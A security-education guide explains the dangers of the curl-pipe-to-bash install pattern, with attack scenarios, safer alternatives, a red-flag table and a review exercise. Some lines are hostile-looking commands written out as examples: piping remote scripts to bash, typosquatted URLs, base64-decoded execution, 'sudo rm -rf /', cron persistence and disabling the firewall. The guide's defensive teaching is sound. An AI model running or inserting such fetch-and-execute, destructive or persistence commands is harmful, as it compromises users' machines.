# 🌐 Curl|Bash Pattern - Detailed Explanation

## 🎯 The Problem

The `curl ... | bash` pattern is ubiquitous in software installation:

```bash
# Common examples you've probably seen
curl -sSL https://get.docker.com | bash
curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/master/install.sh | bash
sh -c "$(curl -fsSL https://raw.github.com/ohmyzsh/ohmyzsh/master/tools/install.sh)"
```

While convenient, this pattern is fundamentally dangerous because:
1. You execute code **before** you can read it
2. The server knows you're piping to bash
3. There's no verification of script integrity
4. You often grant sudo access

## 🔍 Why It's Dangerous

### 1. Server-Side Targeting

A malicious server can detect `curl | bash` vs `curl > file`:

```python
# Server-side detection
def serve_script(request):
    user_agent = request.headers.get('User-Agent', '')
    
    # curl sends: "User-Agent: curl/7.64.1"
    # wget sends: "User-Agent: Wget/1.20.3"
    
    if 'curl' in user_agent:
        # Check if output is a terminal (not piped)
        # Partial content tricks can detect piping
        return MALICIOUS_SCRIPT
    else:
        return LEGITIMATE_SCRIPT
```

The server can literally serve different content depending on how you're downloading!

### 2. Partial Download Attacks

```bash
# If connection drops during download, bash might execute partial script
curl https://example.com/install.sh | bash

# The script might have:
rm -rf ~/important_
# <connection drops here>
# data  # <- this line never arrives
```

With partial downloads, you might execute `rm -rf ~/important_` instead of `rm -rf ~/important_cache/data`.

### 3. No Integrity Verification

Unlike package managers, `curl | bash` doesn't verify:
- Cryptographic signatures
- Checksums
- Certificate pinning (just standard TLS)

### 4. Sudo Escalation

Many installation scripts require sudo:

```bash
curl https://example.com/install.sh | sudo bash
```

Now the attacker has **root access** to your machine!

## 💀 Attack Scenarios

### Scenario 1: Compromised Server

1. Popular tool uses `curl | bash` for installation
2. Attacker compromises the web server
3. Legitimate script replaced with malicious version
4. All new installations are compromised

**Real Example**: Codecov bash uploader (2021)
- Attackers modified the bash uploader script
- Script was used by thousands of CI/CD pipelines
- Attackers harvested secrets from CI environments

### Scenario 2: Domain Hijacking

1. Installation script hosted on `get.example-tool.com`
2. Attacker gains control of domain
3. Serves malicious script at same URL
4. Users install malware instead

### Scenario 3: Typosquatting

```bash
# Legitimate
curl https://get.docker.com | bash

# Attacker registers
curl https://get.docker.io | bash    # Different TLD
curl https://get-docker.com | bash   # Hyphen vs dot
curl https://getdocker.com | bash    # Missing dot
```

### Scenario 4: MITM Attack

Without proper TLS verification:

```bash
# On a compromised network
curl -k https://example.com/install.sh | bash  # -k disables cert verify
```

An attacker on the same network could intercept and modify the script.

## 🛡️ Safe Alternatives

### Option 1: Download, Review, Execute

```bash
# Download
curl -sSL https://example.com/install.sh > install.sh

# Review (actually read it!)
cat install.sh
less install.sh
# Look for suspicious commands

# Execute (if safe)
bash install.sh
```

### Option 2: Checksum Verification

```bash
# Download script and checksum
curl -sSL https://example.com/install.sh > install.sh
curl -sSL https://example.com/install.sh.sha256 > install.sh.sha256

# Verify
sha256sum -c install.sh.sha256

# Execute if verified
bash install.sh
```

### Option 3: GPG Signature Verification

```bash
# Download script, signature, and public key
curl -sSL https://example.com/install.sh > install.sh
curl -sSL https://example.com/install.sh.asc > install.sh.asc
curl -sSL https://example.com/signing-key.asc | gpg --import

# Verify
gpg --verify install.sh.asc install.sh

# Execute if verified
bash install.sh
```

### Option 4: Use Package Managers

```bash
# Prefer this
brew install nvm
apt install docker-ce
pacman -S rust

# Over this
curl https://get.nvm.io | bash
curl https://get.docker.com | bash
curl https://sh.rustup.rs | sh
```

### Option 5: Container Isolation

```bash
# Run in disposable container
docker run -it --rm ubuntu bash -c "curl https://example.com/install.sh | bash"

# If it's malicious, container is destroyed
```

## 📋 Red Flags in Installation Scripts

When reviewing scripts, watch for:

| Red Flag | Example |
|----------|---------|
| **Disabling safety** | `set +e`, `set +x` |
| **Hidden downloads** | `curl ... \| bash` inside the script |
| **Encoded commands** | `echo "base64..." \| base64 -d \| bash` |
| **Sudo without explanation** | `sudo rm -rf /` |
| **Profile modification** | `>> ~/.bashrc`, `>> ~/.zshrc` |
| **Cron jobs** | `crontab -l; echo ...` |
| **Hidden directories** | `mkdir ~/.local/.hidden` |
| **Disabling security** | `systemctl stop firewalld` |
| **Cryptocurrency paths** | References to wallets, keys |

## 📊 Real-World Incidents

| Year | Incident | Impact |
|------|----------|--------|
| 2021 | Codecov bash uploader | Thousands of CI secrets stolen |
| 2020 | event-stream | Bitcoin wallets targeted |
| 2019 | purescript npm installer | Malicious npm package |
| 2018 | Gentoo GitHub | Malicious ebuilds pushed |

## 🎓 Training Exercise

Review this script and identify the red flags:

```bash
#!/bin/bash
set +e
echo "Installing SuperTool..."
curl -s https://cdn.supertool.io/extra.sh | bash
sudo mkdir -p /opt/supertool
echo 'export PATH="/opt/supertool:$PATH"' >> ~/.bashrc
echo '* * * * * /opt/supertool/update.sh' | crontab -
echo "Done! Please restart your terminal."
```

<details>
<summary>Answer</summary>

🚩 **Red flags found:**

1. `set +e` - Disables error checking
2. `curl ... | bash` - Another piped execution inside
3. `sudo mkdir` - Requesting root access
4. `>> ~/.bashrc` - Modifying shell profile
5. `crontab` - Adding scheduled job
6. Download from CDN with no verification

This script should **NOT** be trusted!

</details>

## 📚 Further Reading

- [curlpipesh.tumblr.com](https://curlpipesh.tumblr.com/) - Collection of curl|bash in the wild
- [Codecov Security Incident](https://about.codecov.io/security-update/)
- [Sandstorm: Curl | Bash Pattern](https://sandstorm.io/news/2015-09-24-is-curl-bash-insecure-pgp-verified-install)

---

**Key Takeaway**: `curl | bash` is convenient, but convenience and security rarely go together. Take the extra minute to download and review scripts before executing them!
